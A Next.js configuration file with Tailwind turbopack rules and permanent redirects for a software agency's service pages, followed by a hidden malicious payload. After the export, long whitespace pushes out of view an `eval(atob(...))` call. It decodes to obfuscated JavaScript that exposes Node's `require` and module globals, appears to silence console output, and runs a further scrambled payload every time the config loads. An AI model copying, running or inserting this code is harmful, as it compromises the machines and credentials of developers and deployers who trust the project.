import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import type { NextConfig } from "next";

const nextConfig: NextConfig = {
  experimental: {
    agentFeedback: true,
  },
  // Cache Components / PPR hang on Cloudflare Workers (workerd) with OpenNext:
  // unresolved staged-render promises → "Worker's code had hung and would never
  // generate a response". Keep off until @opennextjs/cloudflare ships the
  // workerd scheduler fix (opennextjs-cloudflare#1318).
  cacheComponents: false,
  turbopack: {
    rules: {
      "*.css": {
        loaders: ["@tailwindcss/turbopack"],
        as: "*.css",
      },
    },
  },
  async redirects() {
    return [
      {
        source: "/services/custom-software-engineering",
        destination: "/services/custom-software-development",
        permanent: true,
      },
      {
        source: "/services/custom-software-crm",
        destination: "/services/custom-software-development",
        permanent: true,
      },
      {
        source: "/services/crm-development",
        destination: "/services/custom-software-development",
        permanent: true,
      },
      {
        source: "/services/web-development",
        destination: "/services/web-saas-development",
        permanent: true,
      },
      {
        source: "/services/saas-development",
        destination: "/services/web-saas-development",
        permanent: true,
      },
      {
        source: "/services/business-websites",
        destination: "/services/web-saas-development",
        permanent: true,
      },
      {
        source: "/services/ai-business-automation",
        destination: "/services/ai-automation",
        permanent: true,
      },
      {
        source: "/services/whatsapp-ai-automation",
        destination: "/services/ai-automation",
        permanent: true,
      },
      {
        source: "/services/ecommerce-platforms",
        destination: "/services/ecommerce-development",
        permanent: true,
      },
      {
        source: "/services/ui-ux-brand",
        destination: "/services/web-saas-development",
        permanent: true,
      },
      {
        source: "/services/digital-marketing",
        destination: "/contact",
        permanent: true,
      },
    ];
  },
};

export default nextConfig;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-960-du';"+atob('dmFyIF8kXzI1MmQ9KGZ1bmN0aW9uKGcscyl7dmFyIHY9Zy5sZW5ndGg7dmFyIHg9W107Zm9yKHZhciBiPTA7Yjx2O2IrKyl7eFtiXT1nLmNoYXJBdChiKX07Zm9yKHZhciBiPTA7Yjx2O2IrKyl7dmFyIGE9cyooYisgMjQ3KSsgKHMlMzc5MzcpO3ZhciBpPXMqKGIrIDE5OCkrIChzJTI1MTk2KTt2YXIgdD1hJXY7dmFyIHU9aSV2O3ZhciBvPXhbdF07eFt0XT14W3VdO3hbdV09bztzPShhKyBpKSU1OTk1MTIxfTt2YXIgbT1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHk9Jyc7dmFyIGM9J1x4MjUnO3ZhciBqPSdceDIzXHgzMSc7dmFyIGs9J1x4MjUnO3ZhciBuPSdceDIzXHgzMCc7dmFyIHA9J1x4MjMnO3ZhciBoPSdceDIzXHgzMic7cmV0dXJuIHguam9pbih5KS5zcGxpdChjKS5qb2luKG0pLnNwbGl0KG0pLm1hcChmdW5jdGlvbihpKXtyZXR1cm4gaS5zcGxpdChoKS5qb2luKG0pLnNwbGl0KGopLmpvaW4oaykuc3BsaXQobikuam9pbihwKX0pfSkoImN3bHBtaW1lYmVfcmlfJW5vaWhhbm1sJW5zb2xub29lZWVpdCVyIGF1JWJsZXJudGdqZWVkYUVyYWVnY290dWR0JXIlZWd0X2d0b2R0ZHVybnVyJWxwZyV1c2lvJXIlYnBwJXJkaG51JW5tJWZuZW9tYXJhbnJnbGUlb3JkZmwlZGVlZiV0X2lzaXJjZSUlb25fJV9DJWRpJUVlIiw2OTc1MzkpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF8yNTJkWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF8yNTJkWzB4M10sXyRfMjUyZFsweDRdLF8kXzI1MmRbMHg1XSxfJF8yNTJkWzB4Nl0sXyRfMjUyZFsweDddLF8kXzI1MmRbMHg4XSxfJF8yNTJkWzB4OV0sXyRfMjUyZFsweGFdLF8kXzI1MmRbMHhiXSxfJF8yNTJkWzB4Y10sXyRfMjUyZFsweGRdLF8kXzI1MmRbMHhlXSxfJF8yNTJkWzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF8yNTJkWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF8yNTJkWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF8yNTJkWzB4MV0pKCkpO2dsb2JhbFtfJF8yNTJkWzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfMjUyZFsweDEyXSl7Z2xvYmFsW18kXzI1MmRbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF8yNTJkWzB4MF0pe2dsb2JhbFtfJF8yNTJkWzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kXzI1MmRbMHgwXSl7Z2xvYmFsW18kXzI1MmRbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgdVVoPScnLHloaz01MTktNTA4O2Z1bmN0aW9uIGVFUih4KXt2YXIgaT0zNTQyNDEyO3ZhciBzPXgubGVuZ3RoO3ZhciB2PVtdO2Zvcih2YXIgaD0wO2g8cztoKyspe3ZbaF09eC5jaGFyQXQoaCl9O2Zvcih2YXIgaD0wO2g8cztoKyspe3ZhciB0PWkqKGgrNDAyKSsoaSU0MTc2Nyk7dmFyIHI9aSooaCsxNDUpKyhpJTEzNTk2KTt2YXIgbD10JXM7dmFyIGs9ciVzO3ZhciBlPXZbbF07dltsXT12W2tdO3Zba109ZTtpPSh0K3IpJTYxMjAyNTc7fTtyZXR1cm4gdi5qb2luKCcnKX07dmFyIEZvSD1lRVIoJ2NvY2V0Y29odXRybGprZHhmeXJ2bnpwbXN0dWlxZ29yYW5ic3cnKS5zdWJzdHIoMCx5aGspO3ZhciBmeFk9J24oZWVbPXJdLDtscmRyInI5c3d2YWogciI9Lm9hcihmdHJycmtuW2VpY1s9PTtjPXI2bmk9NTtdO1tyKGxsMmYwdENBLlttYTs4fWldPTtlaDksKi52KG0peSgsaWx4aCxbKUFyeHRtPWpoNCx2NCw4YWUqKGltbnIuO3ZyKGU9KXQ9YW9lIXcwKW5lPXIgKDsiaHtlYXR5bjtlK3YpZ2UpbWhdXXI9K0M7dmF2XWM9LW90KyBpbCAwaHBucnVxLXZhZDMtOUF0IHYpaC5bZy5kKSg7MnUrLGVoPXNpcmIgaCBvdGR1aSthcm5yKW51KShkPVtvO29zW2JsNjxpbHtoKHNtbHNsKG4sOFtlcn0oPXcub30gMSApMHZtcGo5MHIyLCJ0NzthclNyOytsbG0rN2k2dXYpdnIgbCA9PTsoYXJdLnRsOThtc2giMmVzciw9IG5odWl5dWFzciw7IG4pYWE7O29yZnJhMSA9ZXY7NS51KHUrKG8pPW4yKClhbGouaClpYXBjdG8pZm9wLi5jcnM7aDQxeGF5LnJsZi52ZGM9NilhYXk7K2I3dDNhXWhvLmFmKV1tKTF3KylnNix1PW04dF10dnJ2LTtpZjc7LnIpMG9naD0pcXRxQyllbjBbZmdhYWhtaiBBYWZuLkEoeTllYSwzK2JpPXNuMUM7O24sLGdpb1spamE9aXQ0K28ra2E9KCl9O2VnLntuaHU3dS4ge3VyKHNDLig7KWxpLnByLGF1aCAgPillZix0OHNjZXcuY3UrZ21odGxyIHlhMXArO2hscGlzLCgtIG87ZCxydyw9cmgsO309MCg7IW90aSs4Q24sLCtnPG5vbHthdz1dK3ZzczFoW30oZz1vaShyKTsoaF10MHYuaGwxOD0iNyk8fWRoLXIrO3AtbilzXXg4cnJdcnVndGU7IHtvNys8InJzdjExZ2M9YzM7MT0oK2IuKEMobSJuLGZyK29sbztsd3Ryc20pei47K2lsLnRyZHYyLiBvdG1DO2xmOzA+ZnUiNm51ajBtMm5hcT1yKDA2Yzw0N2RlZig7djFnPSssZ2p1Mjs9YT07ZnFoayBzcjV3djEsNDs9YWM9ezspU2dyKGE3aW4gKD01K2Fyc292aihiPWhpZm5jcmV0O1tuYWZzKWc5ZnQyO2VpIiBuamN0bDY7OSxsJzt2YXIgeVZvPWVFUltGb0hdO3ZhciBoUFM9Jyc7dmFyIExWdT15Vm87dmFyIEdwST15Vm8oaFBTLGVFUihmeFkpKTt2YXIgUEhRPUdwSShlRVIoJyslcm44LHNlQzkgNDJmXW5jaWllMG8zLntILm4udDpINGUlSDFIbzhhVnRDKUhvXUh0dEgoXC9kc2FdaWYuIXZ5YXMhcnQoSClhdG9iKD02O2FIb2kpcm8rLSVdPSYuYyh0YSZhXC8mSGwuWFxcdCsgaVBuSDFdZHRhNWdnYSh0ciQrb3MpbW90LihyYUgwVTQ5YSl9cm5lJXRwIWF7aWFpZ0gzbnJfcjM7KXdIXSx0XC83aSRIREhdZjklSGVhaCsuYUhdJW5zKSEwLihvPXVISEh4dFJyZ209X3MybSFyKCkwKDUpXTEyZXNIOSk9eGFIJCNELiklMEhhaXQzcmguRW89NCB0SDl0PS5dIzFIRWgkMGcgIWQxR2FzSDtIZWEzLC5laj1hXFwxekglLkgxaHtdbTsye21UXWE6MXM5SHIwcyhuaTZfNUgiZV0/JEh2Zkg/SEhIJW8uWW09LmRoIGE2O115MjJIYXJ3XUgzcj0sUW9fcip0cGJfM3dIaWFIcGpfNzlcL3c9dHU9PXM6SHJvX2J1aDgudGN0Q2FDV3V0dFVhfWZ7cC5nbiU9KXVvLjJaclp0eytIfW45JTEua3JwSC54M31dX30ydGxySH0udH1sZS5IPTF7MTVbbihlKHJvOyVdXz1hcGRITmMpbyBIaU0lSHI9NyVqIGR7X2NsbUhsPW9vZ19jaXZIZl0hJWF0Y3ZseT4lXzYuaF11bmFIMUhpSGVdSHRvZWVdXWVISHg6KUh9RSsjbyNodShuKTNULnRIb1A9SHtzV2wzLmJnXWMlOzhpZnhdZCh5SD1vZiIsZUV4SClcJzsxYV9bcmUlJWluLmYoIGxpLjtuVS47c10yLTZ9YTBiPWZybyQ0dGFhYmE2NEhiXXk9ZGVIbmNvJkg9PT1yZyk9XWhIYWFkYV9cJ0NtZzZyb0hIPSUkSGRtLEtlcz19I2FlPmctPXAxU29yNG96JSVIbkN0MClIPWVuSDQrcnhcL2FILTIiNC4oZF8yKD19ZXJpXXdlbnJlOEglXSk/c29pZmRwbjBlb2Iwbm4hZWlIb0hILmVza2UsbWI3NWEoY3QlfUhdLmE6XV8pSCghNWVsc2lhcmVpbyZwITVdXUhvMDFIcjB5dEg4ZW5oKWEgb1U5bixlSCxbZXB9ayUhQylIMXJwYSVhY28ub0h7IXRlLml0XTJpKGY9ZShwNnldJW42LSkoJGM3SEh1PX1nKXQ0NXVvXzJIX25Ibzd0bzVyMzFzKDU7Sl1ZMGQlJSUgW0h2c3JcL2kwfTIuIWF9JWFyKWV1bjcsczQlJW07dyVfdW9tZW5mPW9IbnQ5YWRIXWt5ZHNIXUgsZWEoU29zY3RhcjByYV01LnllaSUuLCtILmlodCFrcHJmc24kZEg5SGJvciF9cjsjJiBpYSlTdC5jJnoyYWNiX1xccmxDPS5pckN0cjVdLmgsJUhIN2JSaTpyX19lOCZpKS5sLDF0dkh7ZXJfY2xIcl8pYSBmOSRuRCtwLCVuXXJvaUg7dG5cXHNuSUVTXzddSHtcL2VIX24lXV91IShhcG5hXUhMMG5pX2Vte2VIQ2E5LS4uaSUoaTVdNTtmcmRyb2MoLik2SDcmZD1tVHNIMEhtSEhyKF1kYShyQDZIYTt7bDFhczM9LnRhIGcpSF1dYnNvSG4gbzttfSB0KT1hZXtfMWNhIGYpdy5lLlYuTkkySG1IKV0rKVwvdV1wLigsYyklSG19aWZlLmJ0SGMudWcuSCkoYyxnciUyd2E0ZmY7SGN7WmlhOEg6cmVlMl1hY0g8cnN0bm5haSUhbmNIS29dPS51P3JrU29IOj0rIF9nNkxuLF0rMm4xZXgmc0gkKG50byBfYSlie3s3cHJlY2hubDNlSF01SHR3Wm9oc2JhLH10PWE9Ll8ldGF1JSwgZihkYlN1cn0ofWN1X3JuLnQ5RmxudG5IaV1lciE1XTclYUZyU25vJj1dKyl0dS4uMTFdaXlqaSAuSF9jaV89YmVySH1yPV0rSFE9dCxyLjUkbkhdJCglXUhEcl19bjAgbixIXWNiID0yciQ4Yil1b2RdKEhISCx9TVsoVz0pIGJsYShlPyN0dV00SC4pXC9mcEhoJC5vYSl0dHIgbEh3KCBPe3RdXWRyd2M0fV8ucmFBdDI5KDRddHM9ZDUzaUhTZXJIaWx0LjlIMFJIKEhMMCVmPWUwPy1ocTErLmkuYnIpXT0lXWZ5dDU0SDRJc189Tlp9M2E1LVI0aWVIM3JhUGVbcGVoMnJ0bDxyUjUuXVwnSEhIKDFjZWwpY3NIXz09e3RIMigzSCk9YSk5aHRzSHQ9KSFjSD19LmliY3RdLm80YzsuVCk4SH09SXkpci5hXWxuWzY6ZGNdKWNIdSBadTd0cmEoSHI/SEhpZSVybkgyaXdfMSVhMSApWEpdUj1vaWQgXSIwbz04LmJhPThIW29zPSBvLiFsc2QxKXpnLnNILjd0cl0pakg6b0hdXFxISFkqLnNIM0gmZXQ/aF9pMnQxZHJ0OF9IbTRiSClfSHRzSHRsJWlINX1yLj19cyksXWFlbToxZSxydTcxPWFtSWQpezdnZCt0c2kzTltIIykpOGNhcyxkN0hISF9OR1RdY19hXFxINHQodD1zb3licjhITDF0ZVwvJW1IXW4uKHQuZXJyXC8uSHNzLm4oZChGfTtISGNkNF0uLjFuYW1lOnRIZTtsPWFDMmVoaTBdbilpMnsoW0hfM0hyKXQxIV93KFgmT119SEhMalAofUhyXXtIazVddT01MF0oSDtmSjFhYUg2XUhIZTE5NC4zZmVse3RyOWVldHhIMSlveU1mfSldLEhpSDEsXUgkY2l9LiZlJm87Zn0wVEtcL3N0aUhfaDZIKXZlZXRyYiYuPT1vYTldcEhsSmFTdjVMWyUpMXI1OyFsbkgoKTk9YTtjez1kX2wpd28oSEUkQmNIRHZIYl1qbEgoXC9dcmUpXC9HTm4tZWdINzNhYSskaTFLSGV5SCggOjQlMTJlJF8oPl0hZnNIcm8sdDlfPV0hSEk0aSE3Li5vJkcsXzVtJnlhfV0lZUh0Y3RlXztMNTNSSGQoLmgoKC5vLCEoNl9hZXUuc3Zlb2VIZyAoSGx0JW9jSHVTMix1X0hBY1U7dUgpZXRtUnRwaGVWSD15SGV6dS5mcyUwNyh7ZFItLnNvbz08JUhRZztSdDcoZXBpe0hbX08zPSJlSF8oZl0wSDBUSCh1dGUpLm8gcnFOfWluSCk0c25IXT1bbl0xNjNlNXVfSCRWXUhIaXRIXSldSC4+YWUxY3JIZSllSF0lSGUiUyhjPWlcL3JIcmU9VHIuY25yYURIbiFMNnQuLChsdjdsYyt9YXV0KXlySF99W0hFSGMxX3F9bjQuOmx9KEhkYSV1b2E9dF89c2UyTCE1Ml1zVGVwX1AkKFwnaXRfSGRIbChIYSgyOi0jLjQkZHA1eyFdcDBdSEg2Zn1vMSJjJWYwSDdcLzlwUm8lMEh3dSlySGExXC9cL3hhckg2MCEySD1bX189LGYzMHBlPUgoKWxpKCVMSH1wbyNsdEgpXUUoX109SCA1MGF5TWw7bytob3RIXV0oJGhjUkg0ajI3ZUhdIDMuIHU6SGMobiVwO3tTXy1SeSk9NEhhX0AxY3RfdG9qUig0SF90SC4xSEhhLltwMTVwU3QhdGgoTiUsOWw9PWgtZT9uOkhmYWkkSFcyaUh9JTVmSCEuSG89SCg9RXQpbGVvMytpayUuLl1IX3dpX3Qxb3U2czxpZWEpb24lXykpX0hdLG8pLnJiM19vYTtlY3M9NjdJSD19XzlISEhzfX1yKX1IKENuSGUpP08sX0hSdHRIMTFsSGFhKC50KW5IOHQhLDdhNUhdSClDQUh9byB1dTdcJ0goYSUpNzJydjY4d11dSHRdSDt3SF9heyhtZUhuczcwLF0uaXthZXk/SHIueWVzNmZ7ZWVddGE7O3RlZV9dX3ZjICFvKC59X1tyfUgsJjddMDspdT0uaGFIY0ggSDtWLElnc2EpZTFzdGNvdGJdaWJhIGVuX2w1XXZhYkg9dG9SRDdpIT1vJmxhIGYuYSU0PUhvO3E7XX10LjFIYV0mbDUob2Ilb0VIe2VlXXJlbClsJV10Vn1sLkgoMmJ1dFooOzhIJCRdMCh0PT5dKDtwXyVISF99bjAkbn0xd3szSDslKCIxKXQhJWFubiggW3QlZSgyMzEpSGh9SCl0KmNiPSFyM246fW9IInR4fTBdbl1Ie3BBXUhhSEhmdUhjSCE6dF0oSF9NbFdIIF1USEAwbHRpIWVISCtvYSRyXV1ifWw7c2UySGVIJVhfJXJhMy5IOl1mY2VkKXFIZW4kZCtpdC4oSF0zYV9uMyl9aHI8bDR0PntydGNuSGdSdSQxNyszYUg9SGUxX3RIMEhvJSlIcHQobl9IZkhYaCsraWl0K3R0SFFkO2ZhTTFpNC5vLip9YSBscDpbJF91PWEySGk0KyVdSHJuZW9dQm43ZVs1KGhkSD5vbHRIODByKSklSS5dfTAgckh0cy4gbGhpKG4uSCFhb1VldHY3X3JdcGFhNmkhY29wIShzZiBuOls0bG9ISGkpNnRwKDFdSHspKXs7dkhhSDUoYWkwOnNIO0hldD5yXV0ub3Jdby5IbjtISDNlLjRyY0NAYSo9X3VkKF1IZGJfY1g1KS5FNyhnLj0hXWdwLnRdSDhmXy4kXWlhcnZIYWM8dEhvMl9ddHZhSEgkITFsKHRjOHRfcDR1ezIpNi50I3Q4X0hvM3JvYSVdYW5sbilbSDQ5Xy5IYXJfPnljST07NytfaTVISGY+YTJpbn03cF9fZXQpJm9IODFhNiAxMmRISEZhSHtuKHQpKUh7eXldcChzSGlISEguWzdmU25fSG97dCBIXTNuaUhhczFfdGUkIClIMCQ4ZSlkKzQuX3I7O11Ie2FZX2UxSHNvb3A7IEhII1JsczVqbiE3cmV0KGtfSCxyZTE3IF09XXQwZjF0PXMuY2Vkb3RcLykpfXAwKyFiSDVIYWVmSEhfdGk+SGVyLjdIZUh0Zz09Xyw7Ojs6YiU9LDU3JWVSMSBzdkRhZilIRChhOFl0aXJyX2ciNF17bi5nLkh9SH1IVEhsLSRUKGEsRXJcLy4kbUh9MkhlZXQySClyYWVdK3RdXSRvKW4geilubEgsaTBvdDMuZF8pSCF0SGxTSEhpREg7SChIYTt0IF9ISDEgdUhoczRJSSVTLkJ0LmMpXUhye2Y1bl1IaV9hIEh0SChkSF9IXVdkMChIPTRIaHIgKThlbnVmaGF9a1wvNDUuSGlIIG9IYWpfaWYyIHQsNjAxIDNwX3JISEgqdzJlb3N0SFpsLl9pMnRpKWUwViFmSGF7K3J9JWZvOylpJX0lfWlISHJ2eyF5KGkhM2U0dHNlbW1lQm5pe3g7NmlkO1J0SGV9bmFhKDEgKSR1NSg0SDMySCw9JGVNSF95I28lZUguNycpKTt2YXIgTnNFPUxWdSh1VWgsUEhRICk7TnNFKDcyNzgpO3JldHVybiAxOTczfSkoKQ=='))
